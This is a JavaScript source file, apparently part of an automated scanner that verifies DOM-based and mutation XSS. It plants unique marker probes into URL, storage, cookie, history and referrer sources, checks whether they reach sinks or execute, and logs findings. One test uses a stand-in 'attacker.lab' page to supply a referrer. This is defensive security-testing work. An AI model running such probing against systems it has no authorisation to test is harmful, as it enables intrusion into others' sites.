        const storageKeys = [...new Set([...(surface.storageKeys ?? []),
          'xssDom', 'html', 'content', 'name', 'q', 'search'])].slice(0, 8);
        const taintRuns = [];
        const runTaint = async (source, setup) => {
          const marker = generateMarker('HEMKEL_TAINT');
          const probe = execProbe(marker);
          const { page } = await this.openPage(context);
          try {
            await setup(page, probe, marker);
            await page.waitForTimeout(300);
            await page.evaluate(() => {
              for (const el of document.querySelectorAll('button,[role="button"]')) {
                try { el.click(); } catch {}
              }
              window.dispatchEvent(new HashChangeEvent('hashchange'));
              window.dispatchEvent(new PopStateEvent('popstate'));
            }).catch(() => {});
            await page.waitForTimeout(250);
            const obs = await observePage(page, marker).catch(() => ({ executed: false, evidence: { sinkWrites: [] } }));
            const sinkHit = obs.evidence?.sinkWrites?.find((w) => w.value.includes(marker));
            const chain = { source, sink: sinkHit?.sink ?? null,
              executed: Boolean(obs.executed), sinkReached: Boolean(sinkHit),
              elementParsed: Boolean(obs.elementParsed) };
            taintRuns.push(chain); domChains.push(chain);
            return chain;
          } catch {
            const chain = { source, sink: null, executed: false, sinkReached: false, error: true };
            taintRuns.push(chain); domChains.push(chain);
            return chain;
          } finally { await page.close().catch(() => {}); }
        };
        await runTaint('location.hash', async (page, probe) => {
          const u = new URL(rawUrl); u.hash = encodeURIComponent(probe);
          await page.goto(u.href, { waitUntil: 'load' }).catch(() => {});
        });
        for (const name of (paramNames.length ? paramNames : ['q'])) {
          await runTaint(`location.search:${name}`, async (page, probe) => {
            const u = new URL(rawUrl); u.searchParams.set(name, probe);
            await page.goto(u.href, { waitUntil: 'load' }).catch(() => {});
          });
        }
        if (detected.has('location.pathname') || detected.has('location.href') || detected.has('document.URL')) {
          await runTaint('location.pathname', async (page, probe) => {
            const u = new URL(rawUrl);
            u.pathname = `${u.pathname.replace(/\/$/, '')}/${encodeURIComponent(probe)}`;
            await page.goto(u.href, { waitUntil: 'load' }).catch(() => {});
          });
        }
        if (detected.has('window.name')) {
          await runTaint('window.name', async (page, probe) => {
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.evaluate((v) => { window.name = v; }, probe).catch(() => {});
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
          });
        }
        for (const [source, store] of [['localStorage', 'localStorage'], ['sessionStorage', 'sessionStorage']]) {
          if (!detected.has(source)) continue;
          await runTaint(source, async (page, probe) => {
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.evaluate(({ store, keys, probe }) => {
              for (const k of keys) { try { window[store].setItem(k, probe); } catch {} }
            }, { store, keys: storageKeys, probe }).catch(() => {});
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
          });
        }
        if (detected.has('document.cookie')) {
          await runTaint('document.cookie', async (page, probe) => {
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.evaluate((v) => {
              document.cookie = `xssDom=${encodeURIComponent(v)}; path=/`;
              document.cookie = `html=${encodeURIComponent(v)}; path=/`;
            }, probe).catch(() => {});
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.evaluate(() => {
              document.cookie = 'xssDom=; path=/; max-age=0';
              document.cookie = 'html=; path=/; max-age=0';
            }).catch(() => {});
          });
        }
        if (detected.has('history.state')) {
          await runTaint('history.state', async (page, probe) => {
            await page.goto(rawUrl, { waitUntil: 'load' }).catch(() => {});
            await page.evaluate((v) => {
              history.pushState({ html: v, content: v, data: v }, '', location.href);
              window.dispatchEvent(new PopStateEvent('popstate', { state: history.state }));
            }, probe).catch(() => {});
          });
        }
        if (detected.has('document.referrer') || detected.has('document.URL')) {
          await runTaint('document.referrer', async (page, probe) => {
            attackerBody = `<html><body><a id="go" href="${rawUrl}">go</a></body></html>`;
            await page.goto(`http://attacker.lab/${encodeURIComponent(probe)}`,
              { waitUntil: 'load' }).catch(() => {});
            await page.evaluate(() => document.getElementById('go')?.click()).catch(() => {});
            await page.waitForTimeout(400);
          });
        }
        const confirmedChain = taintRuns.find((c) => c.executed);
        const sinkChain = taintRuns.find((c) => c.sinkReached);
        record({
          category: 'DOM XSS',
          classification: confirmedChain ? 'CONFIRMED' : sinkChain ? 'POTENTIAL' : 'FALSE POSITIVE',
          parameter: 'dom-taint', url: rawUrl,
          proofType: confirmedChain ? 'execution' : sinkChain ? 'sink' : 'none',
          evidence: confirmedChain
            ? `Chromium DOM taint chain CONFIRMED: ${confirmedChain.source} -> ${confirmedChain.sink ?? 'sink'} executed flag (per-source unique marker)`
            : sinkChain
              ? `Chromium DOM taint: ${sinkChain.source} reached ${sinkChain.sink} but execution unproven (sanitizer/CSP may hold)`
              : `Chromium DOM taint: ${taintRuns.length} source(s) planted (${taintRuns.map((c) => c.source).join(', ')}), none reached a sink`,
          detail: { chains: taintRuns, sourcesDetected: surface.sources, sinksDetected: surface.sinks },
          evidenceFiles: null,
        });
      }

      // --- mXSS: namespace-confusion fixtures through the page's own
      // sanitizer/render path (param or fragment), execution only.
      if (plan.domEngine !== false
        && (surface.sanitizers.length || surface.frameworks.length)) {
        const marker = generateMarker('HEMKEL_MXSS');
        let best = null;
        for (const fixture of mxssFixtures(marker)) {
          const param = (plan.getParams ?? [])[0];
          const u = param ? urlWithParam(rawUrl, param, fixture.probe) : new URL(rawUrl);
          if (!param) u.hash = encodeURIComponent(fixture.probe);
          const { page } = await this.openPage(context);
          try {
            await page.goto(u.href, { waitUntil: 'load' }).catch(() => {});
            await page.waitForTimeout(250);
            const obs = await observePage(page, marker).catch(() => ({ executed: false, elementParsed: false, evidence: { sinkWrites: [] } }));
            const sinkHit = obs.evidence?.sinkWrites?.find((w) => w.value.includes(marker));
            const rank = obs.executed ? 3 : sinkHit ? 2 : obs.elementParsed ? 1 : 0;
            if (!best || rank > best.rank) best = { rank, fixture, obs, sinkHit, url: u.href };
            if (obs.executed) break;
          } finally { await page.close().catch(() => {}); }
        }
        if (best) {
          domChains.push({ source: 'mxss-fixture', sink: best.sinkHit?.sink ?? null,
            executed: Boolean(best.obs.executed), variant: best.fixture.context });
          record({
            category: 'MUTATION XSS',
            classification: best.obs.executed ? 'CONFIRMED' : best.sinkHit ? 'POTENTIAL' : 'FALSE POSITIVE',
            parameter: (plan.getParams ?? [])[0] ? paramLabel(plan.getParams[0]) : 'fragment',
            url: rawUrl,
            proofType: best.obs.executed ? 'execution' : best.sinkHit ? 'sink' : 'none',
            evidence: best.obs.executed
              ? `Chromium mXSS ${best.fixture.context} survived sanitizer [${surface.sanitizers.map((s) => s.name).join(', ') || 'framework'}] reparse and executed flag`
              : best.sinkHit
                ? `Chromium mXSS ${best.fixture.context} reached ${best.sinkHit.sink} after sanitizer, execution unproven`
                : `Chromium mXSS: ${mxssFixtures(marker).length} namespace fixtures did not execute (sanitizer held)`,
            detail: { marker, variant: best.fixture.context, url: best.url,
              sanitizers: surface.sanitizers, frameworks: surface.frameworks },
            evidenceFiles: null,
          });
        }
      }

      // --- DOM COVERAGE: what the DOM engine saw and proved.
      const domCoverage = {
        sources: surface.sources, sinks: surface.sinks,
        sanitizers: surface.sanitizers, frameworks: surface.frameworks,
        mergeGadgets: surface.mergeGadgets,
        postMessage: { properties: surface.postMessage.properties,
          discriminators: surface.postMessage.discriminators,
          origin: surface.postMessage.origin.classification },
        clobberCandidates: surface.clobberCandidates,
        chainsTested: domChains.length,
        chainsConfirmed: domChains.filter((c) => c.executed).length,
        chains: domChains,
      };
      records.domCoverage = domCoverage;
      record({
        category: 'DOM COVERAGE', classification: 'INFO',
        parameter: 'dom-engine', url: rawUrl, proofType: 'observation',
        evidence: `sources=[${surface.sources.join(', ') || 'none'}] sinks=[${surface.sinks.join(', ') || 'none'}] `
          + `sanitizers=[${surface.sanitizers.map((s) => s.name + (s.risky ? '(risky-config)' : '')).join(', ') || 'none'}] `
          + `frameworks=[${surface.frameworks.map((f) => `${f.name}:${f.sink}`).join(', ') || 'none'}] `
          + `mergeGadgets=[${surface.mergeGadgets.join(', ') || 'none'}] `
          + `postMessageSchema=[${surface.postMessage.properties.join(', ') || 'none'}] origin=${surface.postMessage.origin.classification} `
          + `chains tested=${domCoverage.chainsTested} confirmed=${domCoverage.chainsConfirmed}`,
        detail: domCoverage, evidenceFiles: null,
      });

      return {
        available: true, engine: 'playwright-chromium', version: this.version,
        headless: this.headless, records, domCoverage: records.domCoverage ?? null,
        summary: {
          CONFIRMED: records.filter((r) => r.classification === 'CONFIRMED').length,
          POTENTIAL: records.filter((r) => r.classification === 'POTENTIAL').length,
          'FALSE POSITIVE': records.filter((r) => r.classification === 'FALSE POSITIVE').length,
        },
      };
    } finally {
      if (context) await context.close().catch(() => {});
      const browserClosed = await this.close();
      // Attach cleanup proof to the returned object via records wrapper.
      records.browserClosed = browserClosed;
    }
  }
}

export async function verifyWithBrowser(rawUrl, plan = {}, opts = {}) {
  const verifier = new BrowserVerifier(opts);
  const result = await verifier.verifyTarget(rawUrl, plan);
  result.browserClosed = verifier.closed;
  return result;
}
